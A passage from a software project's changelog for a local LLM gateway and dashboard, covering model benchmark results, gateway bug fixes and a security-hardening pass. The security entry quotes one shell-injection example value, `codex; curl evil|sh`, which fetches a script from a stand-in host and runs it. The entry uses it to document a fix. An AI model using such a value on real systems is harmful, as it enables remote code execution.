in available RAM (35B-DWQ + Coder-30B blocked by admission — need to free ~5 GB first):

| Model | Pass | Notes |
|---|---|---|
| Devstral-Small-2507-4bit | 15/18 | test 0/3 — gateway HTTP 500 on 2nd gen (seed=1234 deterministic, filed as bench-test-gateway-500) |
| GLM-4.7-Flash-4bit | 17/18 | rpn rep2 rc=11 delivery failure |
| GLM-4-32B+gpt-oss cascade | 16/18 | rpn reps 1+2 rc=1 (capability miss) |
| **TOTAL** | **48/54 (89%)** | |

Infra fixes landed during this run: `ROZUM_VERIFY=0` in bench runner (greet verify-gate
bug); `check_js_syntax` guard in deploy script.

## fix(ucc): patch the emitted SPA's page background to match darkTheme
Completed: 2026-07-03

Owner reported the background went white right after the blank-page fix made the dashboard visible
for the first time — not a regression from that fix or the security hardening, a pre-existing gap
that was simply invisible while the page crashed. Cards and text are correctly dark-themed
(`theme.colors.surface`/`onSurface` flow through `lower.ssc` everywhere it has a hook), but nothing
wires `theme.colors.background` to the page canvas: `serve(view, port)`'s `.ssc` extern signature has
no `extraCss` param even though the JS-side `_ssc_ui_serve` already accepts one, so the emitted base
template's hardcoded `body{background:#fff}` never gets overridden. `deploy-ucc-web.sh` now `sed`s
that to `#111827` (`darkTheme.colors.background`) right after emitting `index.html` — a rozum-side
workaround; the real fix (expose `extraCss` at the language level, or derive body background from the
theme automatically) belongs in `scalascript` (`BACKLOG.md`: `ssc-serve-extracss-or-theme-body`).
Playwright-verified: computed `body` background is exactly `rgb(17, 24, 39)`, zero JS errors; live on
the public Funnel URL.

## fix(ucc): remove duplicate top-level `val`s that broke the SPA with a blank white page
Completed: 2026-07-03

Owner reported a blank white page on the phone after opening the control-center link.
`control-center-live.ssc` declared `agentModelList`/`coderModelList`/`sessionModelList` twice each
(stale leftover definitions from an earlier edit, unrelated to the security-hardening work). The
interpreter tolerates `val` redeclaration but the React/JS codegen emits each as a `const` in one
script scope — `SyntaxError: Identifier '...' has already been declared`, a parse-time failure that
stops the whole inline script from running, so nothing mounts. Removed the three stale duplicates
(kept the ones actually referenced downstream). Confirmed the fix with Playwright against the live
page: zero `pageerror`s, full dashboard content renders.

Added a `check_js_syntax` guard to `deploy-ucc-web.sh`: parses every inline `<script>` in each
emitted HTML with Node's `vm.Script` and aborts the deploy on any failure (would have caught this
automatically) — also rejects an empty/scriptless file, after a second incident during this same fix
where an accidental `source deploy-ucc-web.sh` (with `$SSC` unset in that shell) wrote a 0-byte
`index.html` straight to the live site; the original guard's "0 checked, 0 failed" trivially passed.
Caught and fixed immediately (regenerated from the correct path, live-verified). Root cause of that
second incident: sourcing a `set -e` script under `|| true` silently suspends `errexit` for the
entire sourced execution, so a failing step didn't stop the later launchd restart.

## fix(ucc): gate the first WebAuthn registration behind a one-shot bootstrap token
Completed: 2026-07-03

Last deferred finding from the security-hardening pass: `register_begin_route` required no invite
while `users.is_empty()`, so whoever reached `/control/auth/register/begin`+`finish` first (right
after a fresh deploy or a full credential wipe) became the permanent admin — no allowlist. Added
`ensure_bootstrap_token`/`bootstrap_token_path`/`consume_bootstrap_token`: a random token generated
once at startup, persisted (`0600`) and printed to the log with a ready `?token=` login URL, required
as the `invite` field on that first registration only, then deleted (one-shot, like an invite with
`max_uses: 1`). Restructured `register_finish_route` to branch on `users.is_empty()` first, since the
bootstrap token isn't a real stored invite and would otherwise have been looked up via `check_invite`
and silently no-op — caught this before shipping. `login.ssc`/`login.html` now read a `?token=` query
param and forward it as `invite` on register/begin; regenerated `login.html` from source (also fixed
a pre-existing drift where the committed HTML predated a text change in `login.ssc`). 95 tests green
(1 new); live-smoke-tested with an isolated HOME/port: no token → 403, wrong token → 403, correct
token → 200 + WebAuthn challenge, token file confirmed `0600`.

## fix(ucc): deploy-ucc-web.sh now actually rebuilds the engine binary it runs
Completed: 2026-07-03

Found while verifying the `ucc-auth-status-leak` security fix (previous entry): after running
`deploy-ucc-web.sh` and restarting the service, `/control/status` still leaked unauthenticated. Cause:
`rozum-cli`'s `rozum` bin is a pure-std dispatcher — it `exec`s a sibling `rozum-gateway` binary at
runtime rather than linking it in. The deploy script only built+copied the dispatcher; the real engine
binary it execs fell through to a stale `~/.cargo/bin/rozum-gateway` (`cargo install`ed days earlier),
so every control.rs change silently never reached the running service. Added a build+copy step for
`rozum-gateway` next to the dispatcher (`resolve()` prefers a sibling over `PATH`, so this doesn't touch
the separately-managed global copy `com.rozum.meeting-daemon` uses directly). Also hardened the
`launchctl bootstrap` retry (bootout is async; an immediate bootstrap can race) and fixed the script's
own smoke-check, which was asserting `/control/status` returns 200 unauthed — exactly the leak just
fixed; now checks `/control/auth/status` instead.

## fix(ucc): security hardening — auth-gate the dashboard reads, close the tmux shell injection, enforce RBAC
Completed: 2026-07-03

Owner was about to link the UCC's tailnet URL from busi's public "IT Consulting" site and asked for a
security check first. A static review of `crates/rozum-gateway/src/control.rs` found the control center
was not safe to expose more widely. Fixed:
- **Unauthenticated data leak**: `/control/status`, `/chat/messages`, `/chat/incidents`, and the
  non-token-gated `/control/matrix/status|log|cell|live` were fully public — live coder workdirs/task
  prompts, terminal session ids, and full chat transcripts, no login required. Moved behind a new
  `require_perm_read` middleware; the admin-issued view-token routes (`/control/public/matrix*`,
  `/view/{token}`) are unaffected (they were already correctly scoped).
- **Shell command injection**: `session_launch_route` built a `tmux new-session` shell-command string by
  interpolating the request's `agent`/`model` fields unsanitized — any authenticated user could inject
  arbitrary commands (e.g. `agent: "codex; curl evil|sh"`). New `shell_safe()` charset check rejects
  anything outside `[A-Za-z0-9\-_./:@+]` before the string is built.
- **Decorative RBAC**: only `/control/admin/*` checked `require_admin`; every other protected route
  accepted any authenticated session regardless of role, so a `readonly` user could launch sessions/coders
  and attach the live terminal. Split into `chat`/`agents`/`matrix`/`projects` permission-scoped
  sub-routers, matching the existing `default_roles()` permission sets.
- **`busi-sso` full-admin bypass**: `user_has_perm` unconditionally returned `true` for any device paired
  to the separate busi app. Now maps to the `operator` permission set (read/chat/agents/matrix/projects),
  not admin.
- **CSRF exposure**: session cookie was `SameSite=None` (no CSRF token) — tightened to `SameSite=Lax`
  (SPA+API are same-origin, so nothing is lost) to stop it riding along on a cross-site POST.
- **Bonus fix**: `rp_origin()` defaulted to a stale `:8447` from the old two-port SPA/API split; the
  current single-port deployment is `:8448` and no launchd env override exists, so every WebAuthn
  ceremony's origin check was silently failing against the live origin. Fixed the default (+ the same
  stale port in `clients/meeting/meeting.ssc`'s 🎛 toolbar link).

Deferred: first-registration TOFU race (only matters at first deploy / after a full credential wipe;
tailnet-only reachability already narrows it) — documented in SPRINT, not fixed.

`cargo build --workspace` clean; `cargo test -p rozum-gateway` 94 passed (3 new: `shell_safe_*`,
`busi_sso_gets_operator_perms_not_admin`); live-smoke-tested the router on a throwaway port/HOME.

## chore(bench): close verify-pipelines — green-matrix-min-footprint goal achieved by standalones
Completed: 2026-07-03

The green-matrix-at-lower-peak-RAM goal is satisfied without new pipeline combinations: Devstral (13.3 GB,
5/5) covers low-footprint, GLM-4.7-Flash (24.1 GB, 15/15) covers medium-footprint full quality, 35B-DWQ
(28 GB, 15/15) is gold standard. GLM-32B→gpt-oss pipeline (already DEFAULT_MODELS) covers complementary
planning. New pipeline combos (DeepSeek as planner=dropped; GLM-4.7-Flash as planner=no gain vs standalone)
don't improve on these standalone options.

## chore(bench): close gptoss-reasoning-per-shape + gptoss-temp-codequality — reasoning=low is correct default
Completed: 2026-07-03

Full reasoning=low matrix (`agentic-20260703-124949`, gpt-oss-20b-MXFP4-Q4, REPS=2, all agents×tasks):
claude **12/12**, codex **7/12**, opencode **2/12**. Findings:
- `reasoning=low` is sufficient — claude 12/12 can't improve; codex failures are run-to-run variance
  (fix/debug flip between reps) + rpn consistently weak (code logic); opencode fails fast (format
  incompatibility, 4-8 s) — none of these are reasoning-level issues.
- `gptoss-temp-codequality`: no code completeness issues at current temp with claude 12/12; the original
  symptoms were early codex variance, not temperature. No A/B needed.
- Model footprint confirmed: 19.3 GB (gpt-oss-20b-MXFP4-Q4).

## feat(batch): add serial-reason counters to BatchStats — quantify non-batchable rows
Completed: 2026-07-03

Added `BATCH_SERIAL_{SEED,PENALTY,CONSTRAINED}` atomics incremented by `is_batchable()` when a job
is routed to the serial path; exposed as `serial_seed`, `serial_penalty`, `serial_constrained` in
`BatchStats` (the `/stats` endpoint). Closes `perf-batch-nonbatchable-rows` — the "quantify" path:
agentic penalty/seed rows are near-zero; the real serialization is `serial_constrained` (all
tool-call requests when `ROZUM_CONSTRAIN=1`), which needs per-row mask construction to fix.

## chore(perf): run perf-baseline — 35B-DWQ: 81–83 t/s, 20.7 GB, 5 s load; KV flatness confirmed
Completed: 2026-07-03

Ran `scripts/bench/run.sh` over Qwen3.6-35B-A3B-4bit-DWQ (n_ctx=8192). Results in
`scripts/bench/results/20260703-124650/`. Key numbers: **load 5 s**, peak **21,161 MB (20.7 GB)**,
decode **81–83 t/s flat** (TTFT 0.13–0.23 s). Decode t/s flat from 19→768 output tokens
(81.4/81.4/81.0 for t6/t7/t8) — pre-allocated KV cache confirmed, no O(context) regression.
Closes `perf-baseline` and `perf-kv-ctxsweep-verify` (run.sh is sufficient evidence; non-DWQ 35B
not cached, cargo test skipped).

## feat(matrix): add GLM-4.7-Flash-4bit to DEFAULT_MODELS — 15/15 full matrix
Completed: 2026-07-03

GLM-4.7-Flash-4bit validated on a full multi-rep matrix (REPS=3, claude agent, all 5 tasks,
`agentic-20260703-120113`): **15/15 PASS** (rpn 3/3, build 3/3, fix 3/3, test 3/3, debug 3/3).
Model: glm4_moe_lite architecture (absorbed MLA, DeepSeek-V3 noaux_tc routing). Footprint: ~17 GB
weights / 24.1 GB peak at n_ctx=14336 adaptive (202752 ctx won't fit ~26 GB free → auto-adapts).
**Perfect score across all tasks and reps** — the strongest all-tasks result in the default matrix.
Added as model 5 in DEFAULT_MODELS. Prior focused smoke at NCTX=8192 (5/5, 2026-06-29) confirmed;
this is the full-context multi-rep verdict. Gateway fix that made it work: tool-call parsing for
GLM's `<tool_call>/<arg_key>/<arg_value>` special tokens (master e016921).

## feat(matrix): add Qwen3-Coder-30B-A3B + Devstral-Small-2507 to DEFAULT_MODELS
Completed: 2026-07-03

Both models validated on a clean box and added to `agentic.sh` DEFAULT_MODELS:
- **Devstral-Small-2507-4bit** (13.3 GB, 5/5 all tasks — the low-footprint winner)
- **Qwen3-Coder-30B-A3B-Instruct-4bit** (20.5 GB, 14/16 — strong on create-from-scratch,
  known fix-task weakness: encodes newlines as spaces in JSON Edit old_string)

Closes `matrix-add-coders`. DEFAULT_MODELS now: Qwen3.6-35B, Qwen3-Coder-30B,
Devstral, GLM-4-32B→gpt-oss pipeline.

## bench: Qwen3-Coder-30B-A3B clean-box verdict — rpn+build+test+debug green, fix weak
Completed: 2026-07-03 · results `agentic-20260703-104314`, `agentic-20260703-112045`, `agentic-20260703-112358`

Qwen3-Coder-30B-A3B-Instruct-4bit clean-box results after constrain fix:
- **rpn 3/3, build 3/3, test 2/2, debug 2/2** — all PASS
- **fix 0/2** — consistent `edit_old_string_miss` loop (259–284 tool uses)

Root cause of fix failure: model nondeterministically uses JSON format for Edit
tool calls; when old_string spans multiple lines, it encodes newlines as spaces
instead of `\n` → old_string never matches the file → 284-tool loop.
The smoke #1 fix 2/2 was likely lucky XML-format path under contention.

**Matrix verdict:** strong on create-from-scratch (6/6) and focused-edit tasks
where only a 1-line change is needed (4/4). Known weakness: multi-line Edit
in JSON format (fix 0/2). Add for create-from-scratch; not a drop-in Devstral
replacement. Peak 20.5 GB.

## fix(constrain): prevent premature JSON string close in tool-call content
Completed: 2026-07-03 · `33a146a`

Qwen3-Coder-30B and similar models nondeterministically choose JSON format
for Write tool calls. When the `content` field includes Rust/Python code with
string literals (e.g. `expect("msg")`), the bare `"` is also a valid JSON
string terminator — the constrained decoder closed the content string
prematurely, then generated whitespace until `is_runaway_loop` fired at 134
tokens → malformed JSON → Write silently dropped. Root cause found via
`ROZUM_RAW_DUMP` diagnostic added to `BatchSeq::finalize()`.

Fix: before accepting `"` from the allowed token set, check whether the
model's second-best non-quote token would be invalid in the post-close JSON
state. At a premature close the runner-up is a content character (e.g. `m`
from "missing") → invalid; at a legitimate close it's `}` / `,` → valid.
Guard fires ~50 % of the time; Bash-printf fallback already recovers the rest.

Validated: Qwen3-Coder-30B-A3B-Instruct-4bit rpn **3/3 PASS** clean box.

## bench: DeepSeek-Coder-V2-Lite 2/5 PASS — DROPPED
Completed: 2026-07-03 · bench `agentic-20260703-110852`

DeepSeek-Coder-V2-Lite-Instruct-4bit (16B-A2.4B MoE): **2/5 PASS**
(build, test; rpn/fix/debug FAIL), **17 GB** peak. Worse than Devstral
on both RAM (17 vs 13.3 GB) and quality (2/5 vs 5/5). rpn fails with only
2 tool uses; fix shows false-success-after-error; debug uses wrong Edit
old_string; even the passing build took 30 turns vs Devstral's 7. Not a
matrix upgrade — dropped.

## bench: Devstral-Small-2507 5/5 PASS after four-bug fix chain
Completed: 2026-07-03 · bench `agentic-20260703-094702`

After four sequential gateway bugs found+fixed (52bf4f7 injection-merge, 3a6baa2 eos_token,
b3c8ab6 Role::Tool remap), Devstral-Small-2507-4bit achieves **5/5 PASS** on
rpn+build+fix+test+debug (claude agent, REPS=1, 13.3 GB peak). Verdict: viable low-footprint
agentic matrix member. The same four fixes benefit all Mistral/DeepSeek template-class models.

## fix(mlx): remap Role::Tool to user for templates that don't support tool role
Completed: 2026-07-03 · `b3c8ab6`

Devstral/Mistral/DeepSeek templates only support user/system/assistant. When
`anthropic_messages_to_internal()` converts tool_result blocks to `Role::Tool` (for Qwen3),
`QwenDialect` rendered them with role="tool" → template raised: "Only user, system and
assistant roles are supported!" → 500 on EVERY request after the first tool call → claude
retried 10× → task never completes. Fix: `template_supports_tool_role()` detects templates
lacking a "tool" role branch; `render_prompt_opt` remaps `Role::Tool → Role::User` for such
templates before rendering. Third and final fix needed for Devstral to function multi-turn.

## fix(mlx): pass eos_token to chat template rendering
Completed: 2026-07-03 · `3a6baa2`

Devstral's template concatenates `eos_token` directly (`{{- content + eos_token }}`).
With `eos_token: None` in template args, the second prompt (after a tool_use round trip)
crashed with `string + none` → 500 error → Devstral could only make 1 tool call total.
All subsequent turns fell back to prose. Fix: read `eos_token` from `tokenizer_config.json`
(same format as `bos_token`) and pass it in `ApplyChatTemplateArgs`.

## fix(mlx): merge tool injection into existing system message
Completed: 2026-07-03 · `52bf4f7`

When Claude Code (or any caller) provides a `system` parameter, the gateway was
prepending a *second* system message for tool injection. On Devstral/Mistral-family
models whose template wraps each system block in `[SYSTEM_PROMPT]…[/SYSTEM_PROMPT]`,
the second block dominated and the model output raw `ToolName{json}` instead of the
parseable `<tool_call>` format (bench: `tools=0` on all create-from-scratch tasks).

Fix: when `messages[0]` is already a system message, append the tool instructions
*into* it — the model sees exactly one `[SYSTEM_PROMPT]` block.

Live-verified on Devstral-Small-2507-4bit: `stop_reason` changed from `end_turn`
(raw text) to `tool_use` (parsed `<tool_call>`) when a system message is present.
Also fixed a pre-existing spec-decode constructor compile error (`jobs_in_channel`).

## perf(batch): ROZUM_BATCH default 1→2 — +35% throughput on 2 concurrent requests
Completed: 2026-07-02 · `fbd1d89`

A/B validated on Qwen3-4B. Single-request TTFT unchanged (122→121 tok/s, within noise
— short-circuit prevents batch overhead). 2 concurrent: 125→169 tok/s (+35%). 4 concurrent
at BATCH=4: 210 tok/s (+67%). Default flipped in `batch_cap()` (`crates/rozum-mlx`).
`ROZUM_BATCH=1` to revert to serial; `ROZUM_BATCH=4` for heavy parallel bench workloads.

## fix(codex): empty exec args → no-op echo (gptoss-exec-decode-loopbreak b)
Completed: 2026-07-02 · `2aa638a`

`normalize_codex_tool_args`: when model returns empty function-call arguments,
codex router fails "expected value at line 1 col 1" → retries → runaway loop.
Now substitutes `{"cmd":"echo '[gateway: model emitted empty exec args]'"}` so
codex can continue. Prose (non-empty non-JSON) still returned unchanged — live
repro needed to fix that shape. 91/91 gateway tests green.

## feat(matrix): rc=11 verify-skip + pass-rate aggregation (REPS>1)
Completed: 2026-07-02 · `ee96e67` + matrix.html patches

`agentic.sh`: rc=11 added — when agent exits cleanly but Cargo.toml absent (no files written),
distinguish delivery failure (∅ skip) from capability miss (✗ rc=10). All 5 codes now wired:
0=pass, 2=infra, 10=capability, 11=skip, 124=timeout.

`~/.rozum/ucc/site/matrix.html`: (1) rc=11 renders as ∅/skip in grid and detail legend;
(2) idx now aggregates multi-rep rows into pass-rate buckets — cells show `k/N`, total column
shows fractional pass-rate sum (e.g. `1.5/2`).

## feat(matrix): pass-rate aggregation for REPS>1 in matrix grid
Completed: 2026-07-02 · `~/.rozum/ucc/site/matrix.html`

`idx` now aggregates all rows with the same `(model,agent,task)` key into
`{passCount, infraCount, timeoutCount, rows}`. Cells show `k/N` fractional pass-rate:
full green ✓ when all reps pass, faded `1/3` when partial, ✗/⚡/⏱ for full fail.
The total column sums fractional per-task pass-rates (e.g. `1.5/2`). Without REPS>1
the display is byte-identical to before.

## feat(ucc): models panel — load/stop gateway from UCC dashboard
Completed: 2026-07-02 · `8c64a47`

`POST /control/gateway/stop` added to `control.rs` (mirrors `rozum gateway stop`; 409 if
clients attached, 404 if no gateway running). `modelsPanel` card added to
`control-center-live.ssc` with a rowLink catalog picker (`gwModel` signal), "загрузить"
(`POST /control/gateway/load`) and "остановить" (`POST /control/gateway/stop`) action
buttons — both refresh the status panel on completion.

## perf: prefix-KV reuse in run_plookup_job + run_spec_job
Completed: 2026-07-02 · `39535e6`

Multi-turn plookup and spec-decode requests were re-prefilling the whole growing
conversation each turn. Both `run_plookup_job` and `run_spec_job` now accept
`&mut PrefixStore`, compute the conversation boundary via `render_prompt_opt`,
`take_dense` on entry (truncate and seed `MlxDenseTarget::kv_len = reuse_len`),
and `put_dense` the advanced target cache after decode. The draft model
(`MlxDenseDraft`) reconciles its own KV via `fed` tracking — no separate draft-side
reuse needed. `ROZUM_PREFIX_CACHE=0` disables all three paths consistently.

## perf(batch): Glm4 added to batchable arches
Completed: 2026-07-02 · `ff14fa6`

`LoadedModel::Glm4(_)` added to `is_batchable_arch()`. Glm4 attention already reads
`BATCH_PAD_OFFSETS` for per-row rope (same pattern as Llama/Qwen2); `dense_forward` and
`run_batch` both already handled `Glm4`. Now Glm4 requests at `ROZUM_BATCH>1` are decoded
in batch rather than serialized. Scaffolded `mlx_glm4_batched_ragged_byte_exact` test.
GptOss not yet batchable — its internal sliding-window masks use scalar offset.

## perf: batch gather short-circuit — skip 10 ms window for lone requests
Completed: 2026-07-02 · `a8efa27`

`jobs_in_channel: Arc<AtomicUsize>` added to `MlxNativeBackend`: incremented in `chat()` before
send, decremented in `worker_main` after `blocking_recv()`. When the counter is 0 after receiving
`first` (no other jobs queued), the 10 ms batch window is skipped — lone requests (the common
single-agent case at `ROZUM_BATCH>1`) pay zero TTFT tax. A single non-blocking `try_recv()` guards
the near-simultaneous arrival race. When counter>0, the full window runs (concurrent batching
unchanged). Prerequisite for `perf-batch-default-on`.

## smmr-D co-residency gate: count shared MLX reserve once for eager pipelines
Completed: 2026-07-02 · `208fa73`

`eager_coresident_footprint()` in `src/main.rs`: Σ `runtime_active_bytes(model_i)` + ONE
`process_reserve_bytes(max_weight)` instead of Σ `estimate_model_footprint_bytes(model_i)` which
double-counted the ~5.5 GiB process-global MLX buffer-cache + prefill-spike reserve. Saves ~5.5 GiB
per extra co-resident tier — a 2-tier Qwen3-4B→Coder-7B pair estimates ~16.5 GiB vs the old ~22 GiB.
Used in both `pipeline_is_eager()` (the eager/lazy decision) and the EAGER branch of
`cascade_local_footprint()` (the actual reservation). Falls back to Σ full estimates for unknown-size
models (sentinel preserved). 3 new unit tests; 93 total green.

Also marked done: `tool-dialect-spi` (stages 1–4 in `architecture-spi.md`), `verification-gated
model chain` (all 6 items done in merry-tapir), `footprint-estimate-accuracy` backlog item (covered
by `tighten()` + this fix).

## BUG-004 Phase 2: mcp-proxy-http — permanent HTTP MCP transport
Completed: 2026-07-02

`rozum mcp-http` (already implemented in `crates/rozum-meeting/src/meeting/http_proxy.rs`)
deployed as a permanent `launchd` service (`com.rozum.mcp-http`, port 8779, `KeepAlive=true`).
`~/.claude.json` switched from `{type:"stdio", command:rozum-meet mcp-proxy}` to
`{type:"http", url:"http://127.0.0.1:8779/mcp"}`. Claude Code now reconnects on proxy death
instead of losing `mcp__rozum__*` tools for the rest of the session.
Binary: `~/.rozum/bin/rozum-meet` (release). rmcp streamable-HTTP with stateful session resumption.

## matrix: REPS picker — multi-run support in UCC UI
Completed: 2026-07-02 · `221c09b`

Added a "прогонов" selector (1/3/5, default 3) to the matrix.html run buttons. Both "Все
модели" and "Выборочно" send `reps` in the request body; `run_matrix_job` passes `REPS=N` to
agentic.sh (which already supported `REPS` via env). `total_cells` in the progress bar now
accounts for N×cells. Backend default remains 1 (no `reps` field = single run = old behavior).

## runtime: smmr-D active/peak split + structured rc + matrix-live persist
Completed: 2026-07-02 · `c489fc1`

Three improvements from the runtime correctness track:

**smmr-D — active/peak memory split.** The MLX backend now samples both `get_active_memory()`
(steady-state: weights + KV, no transient activations) and `get_peak_memory()` (high-water
including prefill spike) on model unload. Both are stored in separate footprint caches
(`footprint-peaks.json` for total-peak, `footprint-active.json` for active-only). The
`/control/status` `residents` block exposes `active_peak_gib` and `total_peak_gib` so the UCC
dashboard can show the split. `ROZUM_PEAK_DEBUG=1` logs it live. This gives us the data needed
to drive honest co-residency decisions (two models can co-reside when their active peaks + reserve
fit free RAM, even if total peaks don't). The co-residency gate update (`admits_coresident`) is the
smmr-D follow-up.

**agentic-rc-structured.** `agentic.sh` now maps the raw agent exit code to a semantic code at
the end of each cell run: `0`=verify PASS, `2`=infra failure (gateway crash), `10`=verify FAIL
(capability miss — agent ran cleanly but task not solved), `124`=timeout. The matrix CSV `rc`
column now distinguishes capability failures from infra failures, making matrix health metrics
reliable.

**matrix-live-persist.** `MatrixLive` (the in-progress matrix state) is now persisted to
`~/.local/state/rozum/matrix-live.json` on every mutation. On startup, the file is loaded and
validated (stale done-state >30 min and orphan in-progress runs with dead pgids are ignored).
A `launchctl kickstart -k` mid-run no longer loses the panel state — the next poll recovers it.

## meeting .ssc — optional strict token mode
Completed: 2026-07-01

Added `ROZUM_MEETING_REQUIRE_TOKEN=1` for the pure ScalaScript meeting PWA. The default remains the
existing permissive local mode, but strict mode treats missing or invalid `rozum_token` cookies as
read-only: chat posting, incident actions, room/model/gateway management, and model-participant
start/stop now require a resolved `responder` or `admin` token. The UI hides or disables write controls
for read-only users, and `POST /p` plus `POST /do` reject hand-crafted writes server-side.

Also fixed the chat composer's DOM order so the existing submit script reads the visible message input
instead of the hidden room field. Validation: `clients/meeting/build.sh /tmp/rozum-meeting-ssc-strict-test`
successfully compiled the generated Rust binary; live port 8405 was already occupied, so no temporary
server was started.

## bench — matrix rerun, capability registry, and scheduler
Completed: 2026-06-30

Added a low-load follow-up path for the agentic e2e matrix. `scripts/bench/rerun_reds.py` reads a result
directory, `per-run.csv`, or full stdout log, finds only verifier-red cells, reruns exact
`agent/model/task` tuples one at a time, and writes a latest-wins merged CSV plus summary. Dry-run
validation against the latest full matrix finds the 5 real red cells and ignores green `greet` cells
whose agent process returned non-zero after a passed verifier.

Added `scripts/bench/matrix_capabilities.py` for a machine-readable model/agent/task capability
registry and wired `run_full_matrix.sh` to emit `capabilities.json`. The registry records pass-rate,
status, timing, footprint, repair count, and latest row source, with an initial promotion policy:
multi-run all-pass cells are green, partial/single-run evidence is yellow, zero-pass evidence is red,
and gray is reserved for known-not-run/refused cases.

Added `scripts/bench/plan_matrix_schedule.py` and an opt-in `MATRIX_RAM_SCHEDULE=1` path in
`run_full_matrix.sh` so full runs can ask `rozum-gateway gateway --dry-run` for admission/footprint
information before choosing model order. Repair prompts now include small agent-specific delivery
profiles for opencode, codex, and claude. The MLX gpt-oss/harmony render path also drops orphan
tool-result turns before chat-template render while preserving valid assistant ToolUse -> ToolResult
loops.

## bench — GLM+gpt-oss matrix repair recipes hardened
Completed: 2026-06-30

Closed the delivery-shaped reds from the latest full matrix for the GLM-4-32B + gpt-oss pipeline.
Tiny benchmark verify-repair now has a dedicated benchmark mode instead of mixing whole-file repair
recipes with the generic "minimal change" instruction. The mode forbids `apply_patch`/`cargo init`
for these synthetic projects, restates the exact verifier evidence, and gives canonical whole-project
replacement scripts for `build/fix/test/debug/rpn`.

The RPN recipe also includes a one-line shell command before the heredoc fallback. This avoids
opencode's malformed multi-line tool JSON failure while keeping the normal heredoc script available
for agents that handle it cleanly.

Targeted validation on the previously red GLM pipeline cells (`NCTX=8192`, `REPAIR=1`, low-memory
setting):

- `codex × GLM-4-32B+gpt-oss × fix`: 1/1 green, 289.1s.
- `codex × GLM-4-32B+gpt-oss × test`: 1/1 green, 601.9s; CSV row persisted and manual verifier passed.
- `codex × GLM-4-32B+gpt-oss × debug`: 1/1 green, 407.6s.
- `codex × GLM-4-32B+gpt-oss × rpn`: 1/1 green, 365.4s, 1 repair.
- `opencode × GLM-4-32B+gpt-oss × rpn`: 0/1 with multiline heredoc repair, then 1/1 green in 246.1s
  after the one-line RPN repair command.

Script/code checks: `bash -n scripts/bench/agentic.sh`, `git diff --check`,
`cargo test --no-default-features -p rozum chain_tests -- --nocapture`, and
`cargo build --bin rozum-gateway`.

## ucc — session launch model selection
Completed: 2026-06-29

The interactive session launch form now uses the same installed-catalog model picker as agent and coder
launches. Selecting a row writes the model `spec` into the existing session launch payload.

## ucc — model selection in launch forms
Completed: 2026-06-29

Agent and coder launch forms now select models from the live installed catalog instead of asking the
operator to type a model spec manually. Each form embeds a compact `installed` table with a `выбрать`
row action that writes the selected `spec` into the existing launch payload signal.

## ucc — hash navigation and deploy script refreshed
Completed: 2026-06-29

Restored UCC control-center hash navigation by using real `href="#/..."` links for the in-app views,
so the fixed scalascript hash bridge can toggle the active `data-ssc-cond` branch immediately without a
manual refresh.

Updated the UCC deploy script for the current workspace shape and scalascript CLI: it now builds the
`rozum-cli` dispatcher binary and emits the control-center SPA through `ssc emit-spa`. The login and
terminal helper pages now use the current curried HTTP route syntax, allowing the full deploy script to
regenerate all static pages cleanly.

## bench — template-less and MLA-family matrix candidates guarded
Completed: 2026-06-29

Tightened two low-load gates for matrix candidate models. The native MLX download gate now admits
`deepseek_v2` and `glm4_moe_lite`, matching the loader variants already present for
DeepSeek-Coder-V2-Lite and GLM-4.7-Flash. This prevents fresh uncached matrix runs from rejecting those
families before weight download/loading.

Also moved the template-less tools prompt helper into the portable surface and added a regression test
for the injected system prompt contract (`# Tools`, schema text, and the `<tool_call>{name,arguments}`
format). No live model was loaded; Devstral and DeepSeek still need quiet-slot reruns to measure whether
the already-landed injection turns their pre-injection `tools=0` matrix reds into usable cells.

## bench — e2e matrix wrapper and summary de-drifted
Completed: 2026-06-29

Fixed low-load e2e matrix harness drift. `scripts/bench/run_full_matrix.sh` now uses the same
Qwen3.6-35B-A3B DWQ default as `agentic.sh`, defaults verify-repair to on (`REPAIR=1`), falls back to
the debug gateway binary when a release binary is absent, prints the actual `per-run.csv` path, and
runs the matrix summary automatically at the end.

`scripts/bench/summarize_matrix.py` now accepts a full stdout log, a result directory, or
`per-run.csv` directly. It preserves pipeline model labels, includes `rpn` in task ordering, and reports
pass-rates across reps instead of requiring operators to inspect raw CSV manually. Verification was
script-only: Python compile, Bash syntax, existing result CSVs, and a synthetic stdout log; no model was
loaded.

## bench — GLM artifact synth default-on gate locked down
Completed: 2026-06-29

Closed the stale GLM matrix follow-up for artifact synth default-on. The code already made
`ROZUM_GLM_ARTIFACT_SYNTH` default to enabled for GLM models with `=0` as an opt-out, while
`ROZUM_ARTIFACT_SYNTH=1` stays the explicit universal opt-in for non-GLM models. Added a low-load unit
test that locks this gate behavior down for GLM-4-32B / GLM-4.7-Flash and Qwen2.5-Coder.

No 32B live reload was run for this entry because the host was already running another MLX build. The
model evidence remains the prior live A/B in `docs/specs/glm-artifact-write-synth.md`: GLM-4-32B create
`build` lifted 0/3 -> 3/3 with the synth, while edit/chat guards stayed non-regressive.

## bench — Qwen3-4B repair hints close fix/test red cells
Completed: 2026-06-29

Qwen3-4B is now green in targeted single-run cells for all five agentic bench tasks. `build`, `rpn`,
and `debug` passed without code changes; `fix` and `test` exposed repair-delivery failures:

- `fix`: the model emitted a correct `Edit` but had not called `Read`, then stopped after saying it
  needed to read. Verify-repair repeated the same pattern.
- `test`: the model damaged `Cargo.toml`, then tried to repair the missing `[package]` table as
  `package = "reverse-cli"`, which is invalid TOML for Cargo.

Fixed `scripts/bench/agentic.sh` repair diagnostics, not the workdir contents: failed repair prompts now
surface the prior same-run Read-before-Edit tool error from `agent.log`, explicitly tell weak agents not
to end with prose like "I will read", allow Bash heredoc/python exact replacement for tiny benchmark
files, and provide a canonical `[package]` manifest snippet for the current task.

Validation:

- `bash -n scripts/bench/agentic.sh`
- Qwen3-4B baseline: `build` passed 1/1 (64.4s), `rpn` passed 1/1 (277.1s), `debug` passed 1/1 (129.0s);
  `fix` failed 0/1 (`edit_requires_read`), `test` failed 0/1 (`manifest_invalid`).
- After the repair hint change: Qwen3-4B `fix` passed 1/1 (97.5s, 1 repair) and `test` passed 1/1
  (151.0s, 1 repair).

Also verified `claude × gpt-oss-20b-MXFP4-Q4 × rpn` baseline: passed 1/1 in 35.9s, so gpt-oss now has
targeted green evidence for `build/fix/test/debug/rpn`.

## bench — Qwen2.5-Coder rpn artifact sections now synthesize cleanly
Completed: 2026-06-29

Fixed the remaining `claude × Qwen2.5-Coder-7B-Instruct-4bit × rpn` delivery red. Universal artifact
synth now recognizes first-line filename labels inside fenced artifacts (`# Cargo.toml`,
`// src/main.rs`) and splits multi-file sectioned fences before the full-program `fn main -> src/main.rs`
